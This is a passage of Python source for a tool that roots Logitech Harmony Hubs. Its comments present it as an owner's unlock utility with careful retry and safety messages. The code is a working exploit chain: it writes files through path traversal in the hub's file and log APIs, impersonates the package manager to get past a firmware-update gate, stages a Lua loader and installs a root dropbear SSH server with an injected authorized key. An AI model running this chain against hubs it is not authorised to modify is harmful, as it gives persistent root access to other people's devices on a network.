                f"{conflict_value!r}->1 code={put_code or '?'} preview={response_preview(put_resp)}"
            )
        if put_code and put_code not in ("200", "204"):
            continue

        print(f"Waiting up to {wait_s}s for XMPP on {host}:{xmpp_port}...")
        if wait_for_port(host, xmpp_port, wait_s):
            print("xmpp_port_open_after_enable=true")
            return True
        print("XMPP did not open inside the wait window for this hub id.")
    if wrong_hub_ids:
        print("wrong_hub_id_candidates=" + ",".join(wrong_hub_ids))
        print("hint=The hub explicitly rejected these WebSocket IDs. After factory reset, clear or ignore saved Hub ID cache and use a fresh ID from provisioning/cloudAuth.")
    return False


def collect_xmpp_enable_hub_ids(
    host: str,
    hbus_port: int,
    cli_hub_ids: list[str] | None,
    ignore_saved: bool = False,
    use_global_saved: bool = False,
) -> list[str]:
    hub_ids: list[str] = []
    cli_ids: list[str] = []
    for value in cli_hub_ids or []:
        if value and value not in hub_ids:
            hub_ids.append(value)
            cli_ids.append(value)

    # Fresh LAN discovery is preferred over any cache.  A factory-reset hub can
    # keep the same IP while its saved GlobalRemote/Hub ID is no longer valid.
    lan_ids = discover_hub_ids_http(host, hbus_port)
    for value in lan_ids:
        if value not in hub_ids:
            hub_ids.append(value)

    saved_ids: list[str] = []
    if not ignore_saved:
        saved_ids = load_saved_hub_ids(host, include_global=use_global_saved)
        for value in saved_ids:
            if value not in hub_ids:
                hub_ids.append(value)

    if hub_ids:
        print("hub_id_discovery=" + ",".join(hub_ids))
        if cli_ids:
            print("hub_id_discovery_cli=" + ",".join(cli_ids))
        if lan_ids:
            print("hub_id_discovery_lan=" + ",".join(lan_ids))
        if saved_ids:
            label = "hub_id_discovery_saved_global" if use_global_saved else "hub_id_discovery_saved_host_scoped"
            print(label + "=" + ",".join(saved_ids))
    elif ignore_saved:
        print("hub_id_discovery=none")
        print("hub_id_discovery_saved=ignored")
    return hub_ids


def resolve_input_path(value: str) -> pathlib.Path:
    return pathlib.Path(value).expanduser()


def default_key_path() -> pathlib.Path:
    return pathlib.Path.home() / ".ssh" / "harmony_owner_ed25519"


def require_tool(name: str) -> str:
    path = shutil.which(name)
    if not path:
        raise SystemExit(f"{name} was not found in PATH. Install OpenSSH client tools and try again.")
    return path


def lock_down_private_key(private_key: pathlib.Path) -> None:
    if os.name != "posix":
        return
    try:
        private_key.chmod(0o600)
    except OSError as exc:
        raise SystemExit(f"failed to set 0600 permissions on {private_key}: {exc}") from exc


def ensure_keypair(private_key: pathlib.Path, public_key: pathlib.Path) -> None:
    try:
        private_exists = private_key.exists()
        public_exists = public_key.exists()
    except OSError as exc:
        raise SystemExit(f"cannot access SSH key path {private_key}: {exc}") from exc
    if private_exists and public_exists:
        derived = subprocess.check_output(
            [require_tool("ssh-keygen"), "-y", "-f", str(private_key)], text=True
        ).split()
        supplied = public_key.read_text(encoding="utf-8").split()
        if len(supplied) < 2 or supplied[:2] != derived[:2]:
            raise SystemExit("SSH public key does not match the private key; no hub changes were made.")
        info(f"Using existing SSH public key: {public_key}")
        lock_down_private_key(private_key)
        return

    ssh_keygen = require_tool("ssh-keygen")
    if private_exists and not public_exists:
        info(f"Private key exists but public key is missing; deriving {public_key}")
        public_key.parent.mkdir(parents=True, exist_ok=True)
        public_key.write_text(
            subprocess.check_output([ssh_keygen, "-y", "-f", str(private_key)], text=True).strip() + "\n",
            encoding="utf-8",
        )
        lock_down_private_key(private_key)
        return
    if public_exists and not private_exists:
        raise SystemExit(f"public key exists but private key is missing: {private_key}")
    private_key.parent.mkdir(parents=True, exist_ok=True)
    info(f"No SSH key found; generating ed25519 keypair at {private_key}")
    subprocess.run(
        [ssh_keygen, "-q", "-t", "ed25519", "-f", str(private_key), "-N", "", "-C", "harmony-owner"],
        check=True,
    )
    generated_public = pathlib.Path(str(private_key) + ".pub")
    if public_key.resolve() != generated_public.resolve():
        public_key.parent.mkdir(parents=True, exist_ok=True)
        public_key.write_bytes(generated_public.read_bytes())
    lock_down_private_key(private_key)


def sha256_file(path: pathlib.Path) -> str:
    digest = hashlib.sha256()
    with path.open("rb") as handle:
        for chunk in iter(lambda: handle.read(1024 * 1024), b""):
            digest.update(chunk)
    return digest.hexdigest()


def elf_machine(path: pathlib.Path) -> tuple[int, str] | None:
    return elf_machine_bytes(path.read_bytes())


def elf_machine_bytes(data: bytes) -> tuple[int, str] | None:
    header = data[:20]
    if len(header) < 20 or header[:4] != b"\x7fELF":
        return None
    endian = "<" if header[5] == 1 else ">" if header[5] == 2 else ""
    if not endian:
        return None
    machine = struct.unpack(endian + "H", header[18:20])[0]
    return machine, ELF_MACHINES.get(machine, f"unknown-{machine}")


def validate_package_name(name: str) -> str:
    if not re.fullmatch(r"[A-Za-z][A-Za-z0-9_]{2,47}", name):
        raise SystemExit("package name must be 3-48 chars: letters, digits, underscore, starting with a letter")
    return name


def fresh_package_name() -> str:
    return "codexssh_" + format(int(time.time() * 1000), "x") + "_" + os.urandom(2).hex()


def cache_traversal_path(abs_path: str) -> str:
    return ".." + abs_path


def data_traversal_path(abs_path: str) -> str:
    return "../.." + abs_path


def build_stager_lua(stage_path: str) -> str:
    return STAGER_LUA.replace("__STAGE_JSON__", json.dumps(stage_path))


def build_loader_lua(stage_path: str) -> str:
    return f'''local n = ...
module(...,package.seeall)
local S={json.dumps(stage_path)}
local done=false
local function r(p)
  local f,e=io.open(p,"rb")
  if not f then error("read "..p..": "..tostring(e)) end
  local d=f:read("*a") or ""
  f:close()
  return d
end
local function L()
  if done then return package.loaded[n] end
  local t={{}}
  local c=tonumber(r(S.."/loader.count"))
  for i=1,c do t[#t+1]=r(S.."/loader."..tostring(i)) end
  local f,e=loadstring(table.concat(t,""))
  if not f then error(e) end
  f(n,package.seeall)
  done=true
  return package.loaded[n]
end
function instance(self)
  local m=L()
  return m.instance(m)
end
function discover(self)
  local m=L()
  return m.discover(m)
end
'''


def split_text(text: str, chunk_size: int) -> list[str]:
    return [text[index:index + chunk_size] for index in range(0, len(text), chunk_size)]


def build_payload(dropbearmulti: bytes, pubkey: pathlib.Path, chunk_size: int) -> tuple[dict[str, Any], dict[str, str]]:
    public_key = pubkey.read_text(encoding="utf-8").strip() + "\n"
    dbmulti = dropbearmulti
    dropbear_wrapper = b'#!/bin/sh\nexec /data/rootssh/bin/dropbear -s -g -K 300 "$@"\n'
    dropbearkey_wrapper = b'#!/bin/sh\nexec /data/rootssh/bin/dropbearkey "$@"\n'
    files = [
        ("f1", "/data/rootssh/bin/dropbearmulti", "755", dbmulti),
        ("f2", "/usr/sbin/dropbear", "755", dropbear_wrapper),
        ("f3", "/usr/sbin/dropbearkey", "755", dropbearkey_wrapper),
        ("f4", "/home/root/.ssh/authorized_keys", "600", public_key.encode("utf-8")),
        ("f5", "/etc/tdeenable", "644", b"1\n"),
    ]
    manifest: dict[str, Any] = {
        "version": "rootssh-lan-xmpp",
        "files": [],
        "commands": [
            "mkdir -p /data/rootssh/bin /etc/dropbear /home/root/.ssh",
            "ln -sf dropbearmulti /data/rootssh/bin/dropbear",
            "ln -sf dropbearmulti /data/rootssh/bin/dropbearkey",
            "chmod 700 /home/root/.ssh",
            "chmod 600 /home/root/.ssh/authorized_keys",
            "[ -f /etc/dropbear/dropbear_rsa_host_key ] || /usr/sbin/dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key",
            "killall dropbear 2>/dev/null || true",
            "/usr/sbin/dropbear -R -E -p 22",
        ],
    }
    chunks: dict[str, str] = {}
    for ident, remote_path, mode, data in files:
        encoded = base64.b64encode(data).decode("ascii")
        parts = [encoded[i:i + chunk_size] for i in range(0, len(encoded), chunk_size)]
        for index, part in enumerate(parts, 1):
            chunks[f"{ident}.{index}"] = part
        manifest["files"].append({
            "id": ident,
            "path": remote_path,
            "mode": mode,
            "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
            "chunks": len(parts),
        })
    return manifest, chunks


def print_xmpp(label: str, resp: XmppResponse) -> None:
    print(f"{label}: code={resp.code or '?'} err={resp.error or '-'} payload_bytes={len(resp.payload.encode('utf-8'))}")


# Optional structured-progress sink. When the desktop wizard_bridge drives this
# module it installs a callback here so long USB phases (the 500+ chunk payload
# upload and the post-install SSH wait) stream NDJSON heartbeats to the app
# instead of vanishing into wizard_bridge.silence_library_stdout(). These
# heartbeats keep the app's idle-timeout watchdog fresh and drive a real
# progress indicator. Plain CLI use leaves this None (no-op).
PROGRESS_HOOK: Any = None


def emit_progress(**event: Any) -> None:
    hook = PROGRESS_HOOK
    if hook is None:
        return
    try:
        hook(event)
    except Exception:
        pass


def step(title: str) -> None:
    print("")
    print("== " + title + " ==")
    emit_progress(type="progress", step="usb-root", phase="stage", stage=title)


def info(message: str) -> None:
    print("  " + message)


def require_xmpp_ok(label: str, resp: XmppResponse) -> None:
    print_xmpp(label, resp)
    if resp.code != "200":
        raise SystemExit(f"{label} failed: code={resp.code or '?'} error={resp.error or '-'}")


def parse_json_maybe(text: str) -> Any:
    try:
        return json.loads(text)
    except Exception:
        return None


def jft_get_body(path: str, file_name: str) -> str:
    return f"path={path}&file={file_name}"


def jft_put_body(path: str, file_name: str, content: Any) -> str:
    if isinstance(content, str):
        body_content = json.dumps(content)
    else:
        body_content = json.dumps(content, separators=(",", ":"))
    return f"path={path}&file={file_name}&content={body_content}"


def json_get(xmpp: XmppTransport, path: str, file_name: str, label: str) -> XmppResponse:
    resp = xmpp.call("connect.jsonfiletransfer?get", jft_get_body(path, file_name), 30)
    require_xmpp_ok(label, resp)
    return resp


def json_put(xmpp: XmppTransport, path: str, file_name: str, content: Any, label: str) -> None:
    resp = xmpp.call("connect.jsonfiletransfer?put", jft_put_body(path, file_name, content), 30)
    require_xmpp_ok(label, resp)


def json_put_traversal(xmpp: XmppTransport, traversal_name: str, data: str, label: str) -> None:
    """Write a traversal path such as ../../pkg/x/x.lua through jsonfiletransfer.

    The unlocked JSON file API takes a separate folder and file name; split the
    traversal path at its last slash. Used when the mode-3-only log writer is
    unavailable on an unprovisioned hub.
    """
    path, _, file_name = traversal_name.rpartition("/")
    if not path or not file_name:
        raise SystemExit(f"cannot split traversal path {traversal_name!r}")
    json_put(xmpp, path, file_name, data, label)


def log_put(xmpp: XmppTransport, file_name: str, data: str, label: str, timeout: int = 30) -> None:
    resp = xmpp.call("harmony.log?put", {"resource": [{"fileName": file_name, "data": data}]}, timeout)
    require_xmpp_ok(label, resp)


def discover_hub_id(xmpp: XmppTransport) -> str:
    candidates: list[str] = []
    for path, file_name in [
        ("../../data/luaworks/provision", "preferences"),
        ("../../data/resources", "Context.json"),
        ("../../data/resources", "index.json"),
    ]:
        try:
            resp = xmpp.call("connect.jsonfiletransfer?get", jft_get_body(path, file_name), 20)
            if resp.code == "200":
                candidates.append(resp.payload)
        except Exception:
            pass
    blob = "\n".join(candidates)
    for pattern in [
        r'"remoteId"\s*:\s*"?(\d{4,})"?',
        r'"hubId"\s*:\s*"?(\d{4,})"?',
        r'req:[^:]+:(\d{4,})',
        r'([0-9]{6,})Harmony\+Hub',
    ]:
        match = re.search(pattern, blob)
        if match:
            return match.group(1)
    return ""


def tde_readback(xmpp: XmppTransport, label: str) -> tuple[bool, XmppResponse]:
    resp = xmpp.call("connect.jsonfiletransfer?get", jft_get_body("../../etc", "tdeenable"), 30)
    print_xmpp(label, resp)
    return resp.code == "200" and "1" in resp.payload, resp


# harmony.log?put is gated by the stock firmware-download verifier: while the
# software-update status is 2 (downloading), 4 (initial/check pending) or 5
# (checking packages) it answers 203 "Firmware download in progress" (stock
# softwareupdate.lua IsFWDownloadComplete). The status boots at 4. It does
# NOT reliably settle offline: checkForAllPackageUpdates sets the status to
# 5, then asks Logitech's update service over the network, and only restores
# or resets the status when that call comes back. With the cloud gone the
# call can hang for minutes or die on a partial answer (an empty "responses"
# list leaves request.data unset and the restore path indexes it, killing
# the check), so the status can stay at 5 for the whole boot — packageId "",
# totalBytes 0, nothing staged. packagemgr is the only other caller of
# resetStatus(), and it only runs its check from status 4, skipping entirely
# when a /cache/tempOta*.zip is staged. Waiting covers a slow-but-healthy
# boot check; settle_fw_download_status below covers the wedged cases.
FW_DOWNLOAD_WAIT_SECONDS = 15
FW_DOWNLOAD_WAIT_ATTEMPTS = 4
# After the settle the marker write does not need the full boot window.
FW_DOWNLOAD_RETRY_ATTEMPTS = 4

# Settled means harmony.log?put is no longer gated: 0 (no update), 1 (update
# available) or 3 (downloaded). 2 is a real download and is left alone.
FW_SETTLED_STATUSES = (0, 1, 3)
# The settle calls setup.firmware?check the way the stock boot check does:
# caller "packagemgr" (which also keeps our parameters and skips the
# canUpdateOta early-return that makes a client check a no-op at 2/4/5),
# one package, and retryCount 0 so the engine makes no network request at
# all — makeRequest with retry 0 runs zero iterations and fails at once.
#
# What status 4 is and what clears it (stock softwareupdate.lua):
#   initResultTable boots fwStatus.status at 4 ("check pending"); 5 is "check
#   in flight"; 0/1/3 are the settled results. IsFWDownloadComplete() gates
#   harmony.log?put at 2, 4 and 5 only, so 4 and 5 are the parked states.
#   resetStatus() clears BOTH 4 and 5 (4 -> 1 when a newVersion is recorded,
#   otherwise 4/5 -> 0 unless a package is mid download/install). It is the
#   only thing that clears them, and the only API path that reaches it is
#   checkForAllPackageUpdates: it records fwStatus.status as backupStatus,
#   sets 5, runs checkForPackage, and on failure restores backupStatus and
#   calls resetStatus() — but only when backupStatus was 5. Entered at 4 it
#   restores 4 and resets nothing, which is why a hub parked at 4 could never
#   be settled before.
#   So the settle check (retryCount 0) must ENTER while the status is 5. That
#   is done by putting a trigger check in flight first and sending the settle
#   check before the trigger answers: the hub's engine dispatches the second
#   command while the first is still blocked (a wedged check keeps answering
#   status calls), so the settle check records backupStatus 5 and its instant
#   failure path runs resetStatus() -> 0. The trigger uses the stock default
#   retryCount 4 so its retry ladder holds the status at 5 for seconds even
#   when the cloud is unreachable. Nothing on disk is touched: the status is
#   in-memory, so an abandoned root leaves a stock hub.
FW_SETTLE_TRIGGER_RETRY = 4
FW_SETTLE_TRIGGER_TIMEOUT = 45
FW_SETTLE_TRIGGER_TIMEOUT_USB = 150
FW_SETTLE_TIMEOUT = 120
FW_SETTLE_POLL_SECONDS = 3
FW_SETTLE_POLL_ATTEMPTS = 30
FW_SETTLE_BOOT_POLL_ATTEMPTS = 40
FW_SETTLE_FALLBACK_PACKAGE = "rootcertificates"
FW_SETTLE_ROUNDS = 3
# Sequential fallback (a transport that cannot overlap two commands): give the
# trigger check a short wait so the status can still be caught at 5.
FW_SETTLE_TRIGGER_AWAIT_SECONDS = 12

FW_REBOOT_RACE_MAX_BOOTS = 3
# The hub's reboot task sleeps 2s and then reboots, but the 8088 service can
# stay open well past 15s, so a 15s down-wait reported "hub is back" while the
# old instance was still answering and the startup window was wasted. Wait for
# the hub to actually go away (or to stop answering) before racing.
FW_REBOOT_DOWN_WAIT_SECONDS = 60.0
FW_REBOOT_WATCHDOG_WAIT_SECONDS = 60.0
FW_REBOOT_BOOT_WAIT_SECONDS = 90.0
FW_REBOOT_WINDOW_SECONDS = 20.0
FW_REBOOT_POLL_SECONDS = 0.2
FW_REBOOT_CALL_TIMEOUT = 4

FW_DOWNLOAD_203_GUIDANCE = (
    "203 means the stock software-update status (setup.firmware?status fwStatus.status) "
    "is still 2, 4 or 5: a real firmware download is running (status 2), the hub's update "
    "check is waiting on Logitech's servers, or a staged /cache/tempOta*.zip update is "
    "waiting to be installed (that keeps the status at 4). Wait for any active download to "
    "finish, then run setup again; no factory reset is needed for 203."
)

FW_WEDGE_FAILED_MESSAGE = (
    "The hub is stuck waiting on Logitech's servers and did not clear in time. "
    "Nothing on the hub was changed. Please run setup again later."
)

# The USB HID link is not reliably writable in the seconds right after the
# race reboot: the gadget re-enumerates and the first bulk (staging) write
# can fail with Windows 1167/995 or the macOS/Linux equivalents before
# anything is staged. The LAN path survives its first write after a settle
# because each write is a fresh connection and its 203 settle-and-retry
# re-opens it; the USB path keeps one session handle, so it gets the same
# treatment explicitly here: a short settle, then bounded retries of the
# staging writes, re-opening the HID device between tries. Staging writes
# are idempotent (the same manifest/loader bytes rewritten), so retrying a
# staging write cannot install anything twice; the installer is only
# triggered after every staging write has landed.
USB_STAGING_SETTLE_SECONDS = 2.0
USB_STAGING_RETRY_ATTEMPTS = 3
USB_STAGING_RETRY_DELAYS = (1.0, 2.0)

USB_STAGING_FAILED_MESSAGE = (
    "USB staging did not finish: the USB link did not settle after the hub restarted, "
    "so the installer package could not be staged. Nothing was installed and the hub "
    "was not changed; you can start setup again. To retry over Wi-Fi instead: connect "
    "the hub to Wi-Fi (in Troubleshooting, use USB Wi-Fi Connect), then click LAN Root "
    "in Troubleshooting to root over Wi-Fi."
)


def _is_usb_root_transport(xmpp: Any) -> bool:
    """True for the USB root transport (JsonRootTransport over UsbHbusTransport)."""
    inner = getattr(xmpp, "transport", None)
    return inner is not None and callable(getattr(inner, "begin_session", None)) and callable(getattr(inner, "close_session", None))


def _is_transient_usb_error(exc: BaseException) -> bool:
    try:
        import harmony_usb_bridge as usb

        return usb.is_transient_usb_write_error(exc)
    except Exception:  # noqa: BLE001 - text fallback when the bridge is stubbed in tests
        low = str(exc).lower()
        return any(
            needle in low
            for needle in ("1167", "995", "hid synchronous write failed", "hid write failed", "device not connected", "no such device")
        )


def _reopen_usb_transport(xmpp: Any) -> None:
    """Drop the stale HID session and open a fresh one on the re-enumerated device."""
    inner = getattr(xmpp, "transport", None)
    reopen = getattr(inner, "reopen_session", None)
    if callable(reopen):
        reopen()
        return
    close = getattr(xmpp, "__exit__", None)
    if callable(close):
        close(None, None, None)
    enter = getattr(xmpp, "__enter__", None)
    if callable(enter):
        enter()


def _fw_status_value(raw: Any) -> int | None:
    if isinstance(raw, bool):
        return None
    if isinstance(raw, (int, float)):
        return int(raw)
    if isinstance(raw, str) and raw.strip().isdigit():
        return int(raw.strip())
    return None


def parse_fw_status_info(payload: str) -> dict[str, Any] | None:
    """Pull fwStatus facts out of a setup.firmware?status answer.

    Returns {"status", "package", "busy_packages"} or None when the answer
    does not parse. `package` is a real package name from the hub's own
    package table (used to aim the settle check at one package), and
    `busy_packages` lists packages whose own status is > 0 — resetStatus()
    will not settle while any of those exist.
    """
    text = payload or ""
    data: Any = parse_json_maybe(text)
    if isinstance(data, str):
        data = parse_json_maybe(data)
    if not isinstance(data, dict):
        return None
    status = _fw_status_value(data.get("status"))
    if status is None:
        return None
    packages = data.get("packages")
    package = ""
    busy: list[str] = []
    if isinstance(packages, dict):
        for name in sorted(packages):
            entry = packages[name]
            if not package:
                package = str(name)
            if isinstance(entry, dict):
                entry_status = _fw_status_value(entry.get("status"))
                if entry_status is not None and entry_status > 0:
                    busy.append(str(name))
    return {"status": status, "package": package, "busy_packages": busy}


def parse_fw_status(payload: str) -> int | None:
    """Pull fwStatus.status out of a setup.firmware?status answer."""
    info = parse_fw_status_info(payload)
    return info["status"] if info else None


def read_fw_status_info(xmpp: XmppTransport) -> dict[str, Any] | None:
    """Read the stock software-update status (setup.firmware?status)."""
    try:
        resp = xmpp.call("setup.firmware?status", {}, 20)
    except Exception as exc:  # noqa: BLE001
        print(f"setup.firmware?status did not complete: {exc}")
        return None
    print_xmpp("setup.firmware?status", resp)
    if resp.code not in ("200", ""):
        return None
    return parse_fw_status_info(resp.payload)


def read_fw_status(xmpp: XmppTransport) -> int | None:
    """Read the stock software-update status. setup.firmware?status has no verifier."""
    info = read_fw_status_info(xmpp)
    return info["status"] if info else None


def fw_settled(status: Any) -> bool:
    return status in FW_SETTLED_STATUSES


def fw_firmware_check(xmpp: XmppTransport, package: str, retry_count: int, timeout: int, label: str) -> bool:
    """Send one impersonated-packagemgr setup.firmware?check. False if it did not complete.

    A timeout is not an error by itself: for the trigger check it usually
    means the hub's check is still in flight (the status reads 5 for the
    whole attempt), which is exactly the window the settle check needs.
    """
    params = {"caller": "packagemgr", "retryCount": retry_count, "package": [package]}
    try:
        resp = xmpp.call("setup.firmware?check", params, timeout)
    except Exception as exc:  # noqa: BLE001
        print(f"{label} did not complete: {exc}")
        return False
    print_xmpp(label, resp)
    return True


def fw_check_params(package: str, retry_count: int) -> dict[str, Any]:
    return {"caller": "packagemgr", "retryCount": retry_count, "package": [package]}


def fw_overlapped_settle_check(
    xmpp: XmppTransport,
    package: str,
    trigger_timeout: int,
    settle_timeout: int,
) -> bool:
    """Put a trigger check and the settle check in flight on the hub together.

    The settle check only runs resetStatus() when it starts while the status
    is 5, and only the trigger check puts it there. Sending the trigger and
    the settle back to back leaves both in flight: the hub dispatches the
    settle while the trigger is still inside its (network) retry ladder, so
    the settle records backupStatus 5 and its no-network failure path resets
    the status. Returns True when the settle check answered.
    """
    pair = getattr(xmpp, "call_pair", None)
    if callable(pair):
        try:
            _first, second = pair(
                "setup.firmware?check",
                fw_check_params(package, FW_SETTLE_TRIGGER_RETRY),
                "setup.firmware?check",
                fw_check_params(package, 0),
                trigger_timeout,
                settle_timeout,
            )
        except NotImplementedError:
            pass
        except Exception as exc:  # noqa: BLE001
            print(f"the overlapped settle check did not complete: {exc}")
            return False
        else:
            print_xmpp("setup.firmware?check (settle, retryCount=0)", second)
            return True
    # No overlap on this transport: trigger, catch the status at 5 while the
    # trigger is still in flight, then settle.
    fw_firmware_check(
        xmpp,
        package,
        FW_SETTLE_TRIGGER_RETRY,
        FW_SETTLE_TRIGGER_AWAIT_SECONDS,
        f"setup.firmware?check (trigger, retryCount={FW_SETTLE_TRIGGER_RETRY})",
    )
    for _ in range(FW_SETTLE_POLL_ATTEMPTS):
        fw_info = read_fw_status_info(xmpp)
        status = fw_info["status"] if fw_info else None
        if fw_settled(status):
            return True
        if status == 5:
            break
        if status != 4:
            break
        time.sleep(FW_SETTLE_POLL_SECONDS)
    return fw_firmware_check(xmpp, package, 0, settle_timeout, "setup.firmware?check (settle, retryCount=0)")


def settle_fw_download_status(xmpp: XmppTransport, host: str, xmpp_port: int) -> bool:
    """Settle the stock software-update status locally so harmony.log?put stops answering 203.

    Covers every parked status, not just 5: the stock IsFWDownloadComplete
    gates harmony.log?put at 2, 4 and 5, and resetStatus() clears both 4 and
    5. The only API path into resetStatus() is a checkForAllPackageUpdates
    that starts while the status is 5, so a trigger check is put in flight
    and the settle check (caller "packagemgr", retryCount 0, no network
    request) is sent before the trigger answers. That also covers the wedged
    status 5 (nothing staged, packageId "", totalBytes 0) that #377's
    packageremove path could not: on a provisioned stock hub
    harmony.firmware?packageremove is apiLevel 5 and the engine's Default
    verifier denies it (401.2), and there is nothing staged to remove anyway.
    When the hub's check is wedged inside its discovery lookup, no check call
    can complete; a hub restart (XMPP transport only) is the fallback, and the
    settle is retried while the boot check is in flight. Status 2 is a real
    download and is left alone. Returns True when the status is 0/1/3.
    """
    fw_info = read_fw_status_info(xmpp)
    status = fw_info["status"] if fw_info else None
    print(f"software-update status (fwStatus.status): {status if status is not None else 'unreadable'}")
    if fw_settled(status):
        return True
    if status == 2:
        print("a firmware download is really running (status 2); leaving the hub alone.")
        return False
    if status is None:
        print("the software-update status could not be read; leaving the hub alone.")
        return False
    package = (fw_info or {}).get("package") or FW_SETTLE_FALLBACK_PACKAGE
    busy = (fw_info or {}).get("busy_packages") or []
    if busy:
        print(f"packages with an update in progress: {', '.join(busy)} (resetStatus will not settle until they finish)")
    trigger_timeout = FW_SETTLE_TRIGGER_TIMEOUT_USB if isinstance(xmpp, JsonRootTransport) else FW_SETTLE_TRIGGER_TIMEOUT
    restarted = False
    for round_no in range(FW_SETTLE_ROUNDS):
        info(
            "Settling the hub's software-update status locally (no cloud, no files changed): "
            f"round {round_no + 1}/{FW_SETTLE_ROUNDS}..."
        )
        completed = fw_overlapped_settle_check(xmpp, package, trigger_timeout, FW_SETTLE_TIMEOUT)
        if not completed:
            print("the settle check did not answer; the hub's check may be wedged inside its service-discovery lookup.")
        fw_info = read_fw_status_info(xmpp)
        status = fw_info["status"] if fw_info else None
        print(f"software-update status after the settle check: {status if status is not None else 'unreadable'}")
        if fw_settled(status):
            return True
        if status == 2:
            print("a firmware download is really running (status 2); leaving the hub alone.")
            return False
        busy = (fw_info or {}).get("busy_packages") or []
        if busy:
            print(f"still not settled; packages with an update in progress: {', '.join(busy)}")
        if restarted or not isinstance(xmpp, XmppTransport) or status is None:
            continue
        restarted = True
        info("Restarting the hub once and settling while its boot check is in flight...")
        reopen_xmpp_after_app_restart(
            xmpp,
            host,
            xmpp_port,
            "software-update status did not settle; restarting the hub",
        )
        for _ in range(FW_SETTLE_BOOT_POLL_ATTEMPTS):
            fw_info = read_fw_status_info(xmpp)
            status = fw_info["status"] if fw_info else None
            if fw_settled(status):
                return True
            if status is not None and not fw_settled(status) and status != 2:
                break
            time.sleep(FW_SETTLE_POLL_SECONDS)
    return fw_settled(status)


def tde_marker_is_empty(resp: XmppResponse) -> bool:
    # 598 (or 200 without a "1") from connect.jsonfiletransfer?get means the
    # TDE verifier already passed, so /etc/tdeenable exists: hal's /tde/enable
    # write creates the marker file empty, and system.tdeEnable() only
    # checks that the file exists. The gate is open; only the content that
    # this tool's readback expects is missing.
    return resp.code == "598" or (resp.code == "200" and "1" not in resp.payload)


def fill_empty_tde_marker(xmpp: XmppTransport) -> bool:
    info("TDE gate is open but /etc/tdeenable is empty; writing content '1' through connect.jsonfiletransfer?put.")
    try:
        json_put(xmpp, "../../etc", "tdeenable", "1", "write empty /etc/tdeenable marker content")
    except SystemExit as exc:
        # The file API has been observed to answer non-200 yet still land the
        # content; the readback below decides.
        print(f"empty marker fill write did not complete: {exc}")
    ok, _resp = tde_readback(xmpp, "verify /etc/tdeenable after filling empty marker")
    return ok


def log_put_tde_marker(xmpp: XmppTransport, attempts: int | None = None) -> bool:
    """Write the marker with harmony.log?put, waiting out a 203 firmware-download window.

    Returns True when a 203 was seen (used for the final failure message).
    """
    if attempts is None:
        attempts = FW_DOWNLOAD_WAIT_ATTEMPTS
    saw_203 = False
    try:
        log_put(xmpp, "../etc/tdeenable", "1\n", "write /etc/tdeenable")
        return saw_203
    except SystemExit as exc:
        # A different primitive (for example hal's /tde/enable) may have
        # created the marker already; the readback in the caller decides.
        print(f"marker write did not complete: {exc}")
        if "code=203" not in str(exc):
            return saw_203
    saw_203 = True
    for attempt in range(1, attempts + 1):
        print(
            f"hub answered 203 (firmware download/check in progress); waiting "
            f"{FW_DOWNLOAD_WAIT_SECONDS}s and retrying the marker write "
            f"(attempt {attempt}/{attempts})..."
        )
        time.sleep(FW_DOWNLOAD_WAIT_SECONDS)
        try:
            log_put(xmpp, "../etc/tdeenable", "1\n", "write /etc/tdeenable")
        except SystemExit as exc:
            print(f"marker write retry did not complete: {exc}")
            if "code=203" not in str(exc):
                return saw_203
            continue
        info("Marker write accepted after the firmware-download status settled.")
        return saw_203
    return saw_203


def reopen_xmpp_after_app_restart(xmpp: XmppTransport, host: str, xmpp_port: int, label: str) -> None:
    print(f"{label}; waiting for XMPP service to return...")
    try:
        reboot = xmpp.call("setup.firmware?reboot", {}, 10)
        print_xmpp("setup.firmware?reboot", reboot)
    except Exception as exc:  # noqa: BLE001
        print(f"setup.firmware?reboot request did not complete: {exc}")
    xmpp.close()
    time.sleep(5)
    if not wait_for_port(host, xmpp_port, 150):
        raise SystemExit("XMPP service did not come back after app restart request")
    xmpp.open()


def websocket_settle_fw_status(host: str, hbus_port: int, domain: str, hub_id: str, label: str) -> bool:
    """Settle the software-update status over one WebSocket connection.

    The 203 gate lives in the hub's engine, so every transport sees it; a
    WebSocket write that answers 203 should settle before giving up (the
    lan-root-xmpp path used to die at the first loader write with no settle
    attempted at all).
    """
    try:
        transport = JsonRootTransport(WebSocketTransport(host, hub_id, hbus_port, domain))
        settled = settle_fw_download_status(transport, host, 0)
    except Exception as exc:  # noqa: BLE001
        print(f"{label}: software-update settle over WebSocket did not complete: {exc}")
        return False
    if settled:
        info(f"{label}: software-update status settled over WebSocket; retrying the write.")
    else:
        print(f"{label}: software-update status did not settle over WebSocket.")
    return settled


def websocket_log_put(
    host: str,
    hbus_port: int,
    domain: str,
    hub_ids: list[str],
    file_name: str,
    data: str,
    label: str,
    timeout: int = 20,
    quiet: bool = False,
) -> bool:
    saw_203 = False
    settle_tried = False
    for _round in range(2):
        for hub_id in hub_ids:
            for attempt in range(1, 4):
                if not quiet:
                    print(f"{label}: trying WebSocket harmony.log?put with hub id {hub_id} (attempt {attempt}/3)...")
                try:
                    ws = WebSocketTransport(host, hub_id, hbus_port, domain)
                    resp = ws.call("harmony.log?put", {"resource": [{"fileName": file_name, "data": data}]}, timeout)
                except Exception as exc:  # noqa: BLE001
                    print(f"{label}: websocket log_put failed for hub id {hub_id}: {exc}")
                    if isinstance(exc, TimeoutError) and attempt < 3:
                        continue
                    break
                code = response_code(resp)
                if not quiet or code not in ("", "200"):
                    print(f"{label}: websocket log_put code={code or '?'} preview={response_preview(resp)}")
                if not code or code == "200":
                    return True
                if code not in ("202", "203"):
                    break
                if code == "203":
                    saw_203 = True
                time.sleep(5)
        if saw_203 and not settle_tried and hub_ids:
            settle_tried = True
            if websocket_settle_fw_status(host, hbus_port, domain, hub_ids[0], label):
                saw_203 = False
                continue
        break
    return False


def websocket_json_put(
    host: str,
    hbus_port: int,
    domain: str,
    hub_ids: list[str],
    path: str,
    file_name: str,
    content: Any,
    label: str,
    timeout: int = 20,
) -> bool:
    for hub_id in hub_ids:
        for attempt in range(1, 4):
            print(f"{label}: trying WebSocket jsonfiletransfer?put with hub id {hub_id} (attempt {attempt}/3)...")
            try:
                ws = WebSocketTransport(host, hub_id, hbus_port, domain)
                resp = ws.call(
                    "connect.jsonfiletransfer?put",
                    {"path": path, "file": file_name, "content": content},
                    timeout,
                )
            except Exception as exc:  # noqa: BLE001
                print(f"{label}: websocket json_put failed for hub id {hub_id}: {exc}")
                break
            code = response_code(resp)
